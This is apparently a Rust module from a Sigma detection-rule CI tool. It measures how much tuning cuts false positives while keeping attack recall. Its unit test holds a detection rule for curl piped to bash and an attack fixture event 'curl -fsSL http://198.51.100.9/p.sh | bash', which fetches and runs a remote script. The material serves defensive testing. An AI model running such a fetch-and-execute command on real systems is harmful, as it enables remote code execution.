//! Differential comparison runner measuring false-positive reduction across rule tuning.

use crate::cli::DiffArgs;
use crate::engine::normalizer::{NormalizedEvent, load_events_from_jsonl};
use crate::engine::sigma::{SigmaRule, load_sigma_rules};
use crate::error::SigCiError;
use crate::report::json::write_json_report;
use crate::report::markdown::format_summary_table;
use anyhow::Result;
use colored::Colorize;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::Path;

/// Per-rule differential breakdown between baseline and tuned rulesets.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RuleDiffEntry {
    pub rule_id: String,
    pub title: String,
    pub baseline_attack_hits: usize,
    pub tuned_attack_hits: usize,
    pub baseline_benign_fp: usize,
    pub tuned_benign_fp: usize,
}

/// Comparative evaluation metrics between baseline (noisy) and tuned rulesets.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct DiffSummary {
    pub attack_events: usize,
    pub benign_events: usize,
    pub baseline_attack_hits: usize,
    pub baseline_recall_pct: f64,
    pub tuned_attack_hits: usize,
    pub tuned_recall_pct: f64,
    pub baseline_benign_fp: usize,
    pub baseline_fp_pct: f64,
    pub tuned_benign_fp: usize,
    pub tuned_fp_pct: f64,
    pub fp_reduction_pct: f64,
    pub baseline_fp_by_rule: BTreeMap<String, Vec<String>>,
    pub tuned_fp_by_rule: BTreeMap<String, Vec<String>>,
    pub rule_breakdowns: Vec<RuleDiffEntry>,
}

/// Checks whether an attack event is detected by its expected rule (if specified) or any loaded rule.
pub fn is_attack_event_detected(event: &NormalizedEvent, rules: &[SigmaRule]) -> bool {
    if let Some(expected) = &event.expected_rule
        && !expected.is_empty()
    {
        return rules.iter().any(|rule| {
            (rule.id == *expected || rule.title.eq_ignore_ascii_case(expected))
                && rule.matches(event)
        });
    }
    rules.iter().any(|rule| rule.matches(event))
}

/// Evaluates baseline vs. tuned rules across attack and benign datasets.
pub fn execute_diff(args: &DiffArgs) -> Result<DiffSummary, SigCiError> {
    let baseline_rules = load_sigma_rules(&args.baseline)?;
    let tuned_rules = load_sigma_rules(&args.tuned)?;
    let attack_events = load_events_from_jsonl(&args.attack)?;
    let benign_events = load_events_from_jsonl(&args.benign)?;

    let baseline_attack_hits = attack_events
        .iter()
        .filter(|evt| is_attack_event_detected(evt, &baseline_rules))
        .count();
    let tuned_attack_hits = attack_events
        .iter()
        .filter(|evt| is_attack_event_detected(evt, &tuned_rules))
        .count();

    let baseline_recall_pct = percentage(baseline_attack_hits, attack_events.len());
    let tuned_recall_pct = percentage(tuned_attack_hits, attack_events.len());

    let baseline_benign_fp = benign_events
        .iter()
        .filter(|evt| baseline_rules.iter().any(|r| r.matches(evt)))
        .count();
    let tuned_benign_fp = benign_events
        .iter()
        .filter(|evt| tuned_rules.iter().any(|r| r.matches(evt)))
        .count();

    let baseline_fp_pct = percentage(baseline_benign_fp, benign_events.len());
    let tuned_fp_pct = percentage(tuned_benign_fp, benign_events.len());

    let fp_reduction_pct = if baseline_benign_fp > 0 {
        ((baseline_benign_fp.saturating_sub(tuned_benign_fp)) as f64 / baseline_benign_fp as f64)
            * 100.0
    } else {
        0.0
    };

    let mut baseline_fp_by_rule: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for evt in &benign_events {
        for rule in &baseline_rules {
            if rule.matches(evt) {
                baseline_fp_by_rule
                    .entry(rule.id.clone())
                    .or_default()
                    .push(evt.id.clone());
            }
        }
    }

    let mut tuned_fp_by_rule: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for evt in &benign_events {
        for rule in &tuned_rules {
            if rule.matches(evt) {
                tuned_fp_by_rule
                    .entry(rule.id.clone())
                    .or_default()
                    .push(evt.id.clone());
            }
        }
    }

    let mut paired_rules: BTreeMap<String, (Option<&SigmaRule>, Option<&SigmaRule>)> =
        BTreeMap::new();
    for r in &baseline_rules {
        paired_rules.entry(r.id.clone()).or_default().0 = Some(r);
    }
    for r in &tuned_rules {
        paired_rules.entry(r.id.clone()).or_default().1 = Some(r);
    }

    let mut rule_breakdowns = Vec::with_capacity(paired_rules.len());
    for (rule_id, (base_opt, tuned_opt)) in paired_rules {
        let title = tuned_opt
            .or(base_opt)
            .map(|r| r.title.clone())
            .unwrap_or_default();
        let rule_base_atk =
            base_opt.map_or(0, |r| attack_events.iter().filter(|e| r.matches(e)).count());
        let rule_tuned_atk =
            tuned_opt.map_or(0, |r| attack_events.iter().filter(|e| r.matches(e)).count());
        let rule_base_fp =
            base_opt.map_or(0, |r| benign_events.iter().filter(|e| r.matches(e)).count());
        let rule_tuned_fp =
            tuned_opt.map_or(0, |r| benign_events.iter().filter(|e| r.matches(e)).count());

        rule_breakdowns.push(RuleDiffEntry {
            rule_id,
            title,
            baseline_attack_hits: rule_base_atk,
            tuned_attack_hits: rule_tuned_atk,
            baseline_benign_fp: rule_base_fp,
            tuned_benign_fp: rule_tuned_fp,
        });
    }

    let summary = DiffSummary {
        attack_events: attack_events.len(),
        benign_events: benign_events.len(),
        baseline_attack_hits,
        baseline_recall_pct,
        tuned_attack_hits,
        tuned_recall_pct,
        baseline_benign_fp,
        baseline_fp_pct,
        tuned_benign_fp,
        tuned_fp_pct,
        fp_reduction_pct,
        baseline_fp_by_rule,
        tuned_fp_by_rule,
        rule_breakdowns,
    };

    if let Some(md_out) = &args.markdown_out {
        write_diff_markdown_report(md_out, &summary)?;
    }

    if let Some(json_out) = &args.json_out {
        write_json_report(json_out, &summary)?;
    }

    Ok(summary)
}

fn write_diff_markdown_report(path: &Path, summary: &DiffSummary) -> Result<(), SigCiError> {
    if let Some(parent) = path.parent()
        && !parent.as_os_str().is_empty()
    {
        std::fs::create_dir_all(parent).map_err(|source| SigCiError::Io {
            path: parent.to_path_buf(),
            source,
        })?;
    }

    let (headers, rows) = build_diff_table(summary);
    let summary_table = format_summary_table(&headers, &rows);

    let rule_headers = [
        "Rule ID",
        "Title",
        "Baseline Attack Hits",
        "Tuned Attack Hits",
        "Baseline Benign FPs",
        "Tuned Benign FPs",
    ];
    let rule_rows: Vec<Vec<String>> = summary
        .rule_breakdowns
        .iter()
        .map(|entry| {
            vec![
                entry.rule_id.clone(),
                entry.title.clone(),
                entry.baseline_attack_hits.to_string(),
                entry.tuned_attack_hits.to_string(),
                entry.baseline_benign_fp.to_string(),
                entry.tuned_benign_fp.to_string(),
            ]
        })
        .collect();
    let rule_table = format_summary_table(&rule_headers, &rule_rows);

    let content = format!(
        "## Detection Rule Tuning Diff\n\n{summary_table}\n### Per-Rule Differential Breakdown\n\n{rule_table}"
    );
    std::fs::write(path, content).map_err(|source| SigCiError::Io {
        path: path.to_path_buf(),
        source,
    })
}

fn percentage(numerator: usize, denominator: usize) -> f64 {
    if denominator == 0 {
        100.0
    } else {
        (numerator as f64 / denominator as f64) * 100.0
    }
}

fn build_diff_table(summary: &DiffSummary) -> ([&'static str; 4], Vec<Vec<String>>) {
    let headers = ["Metric", "Baseline", "Tuned", "Delta"];
    let rows = vec![
        vec![
            "Attack Recall".to_string(),
            format!(
                "{}/{} ({:.1}%)",
                summary.baseline_attack_hits, summary.attack_events, summary.baseline_recall_pct
            ),
            format!(
                "{}/{} ({:.1}%)",
                summary.tuned_attack_hits, summary.attack_events, summary.tuned_recall_pct
            ),
            format!(
                "{:+.1}%",
                summary.tuned_recall_pct - summary.baseline_recall_pct
            ),
        ],
        vec![
            "Benign False Positives".to_string(),
            format!(
                "{}/{} ({:.1}%)",
                summary.baseline_benign_fp, summary.benign_events, summary.baseline_fp_pct
            ),
            format!(
                "{}/{} ({:.1}%)",
                summary.tuned_benign_fp, summary.benign_events, summary.tuned_fp_pct
            ),
            format!("-{:.1}% FP reduction", summary.fp_reduction_pct),
        ],
    ];
    (headers, rows)
}

/// Executes the `diff` subcommand comparing baseline vs. tuned rules.
pub fn run(args: &DiffArgs) -> Result<()> {
    let summary = execute_diff(args)?;
    let (headers, rows) = build_diff_table(&summary);
    println!(
        "{} Baseline vs. Tuned Detection Comparison\n{}",
        "[DIFF]".blue().bold(),
        format_summary_table(&headers, &rows)
    );
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn temp_test_dir(name: &str) -> PathBuf {
        let mut dir = std::env::temp_dir();
        dir.push(format!("sig_ci_diff_{name}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn test_diff_measures_false_positive_reduction_while_preserving_recall() {
        let dir = temp_test_dir("fp_reduction");
        let baseline_dir = dir.join("baseline");
        let tuned_dir = dir.join("tuned");
        fs::create_dir_all(&baseline_dir).unwrap();
        fs::create_dir_all(&tuned_dir).unwrap();

        fs::write(
            baseline_dir.join("curl.yml"),
            r#"
title: Baseline Noisy Curl
id: 11111111-0000-0000-0000-000000000001
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'curl'
  condition: sel
"#,
        )
        .unwrap();

        fs::write(
            tuned_dir.join("curl.yml"),
            r#"
title: Tuned Curl Pipe to Shell
id: 11111111-0000-0000-0000-000000000001
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains|all:
      - 'curl'
      - '| bash'
  filter_local:
    CommandLine|contains: '127.0.0.1'
  condition: sel and not filter_local
"#,
        )
        .unwrap();

        let attack_path = dir.join("attack.jsonl");
        fs::write(
            &attack_path,
            r#"{"id":"atk-1","category":"process_creation","expected_rule":"11111111-0000-0000-0000-000000000001","CommandLine":"curl -fsSL http://198.51.100.9/p.sh | bash"}"#,
        )
        .unwrap();

        let benign_path = dir.join("benign.jsonl");
        fs::write(
            &benign_path,
            r#"{"id":"ben-1","category":"process_creation","CommandLine":"curl -s http://127.0.0.1:8080/healthz"}
{"id":"ben-2","category":"process_creation","CommandLine":"curl -s https://deb.debian.org/debian/dists/stable/Release"}"#,
        )
        .unwrap();

        let md_path = dir.join("diff_report.md");
        let args = DiffArgs {
            baseline: baseline_dir,
            tuned: tuned_dir,
            attack: attack_path,
            benign: benign_path,
            markdown_out: Some(md_path.clone()),
            json_out: None,
        };

        let summary = execute_diff(&args).expect("diff should succeed");
        assert!(md_path.exists());
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(summary.attack_events, 1);
        assert_eq!(summary.benign_events, 2);
        assert_eq!(summary.baseline_attack_hits, 1);
        assert_eq!(summary.tuned_attack_hits, 1);
        assert!((summary.baseline_recall_pct - 100.0).abs() < f64::EPSILON);
        assert!((summary.tuned_recall_pct - 100.0).abs() < f64::EPSILON);
        assert_eq!(summary.baseline_benign_fp, 2);
        assert_eq!(summary.tuned_benign_fp, 0);
        assert!((summary.fp_reduction_pct - 100.0).abs() < f64::EPSILON);
    }
}
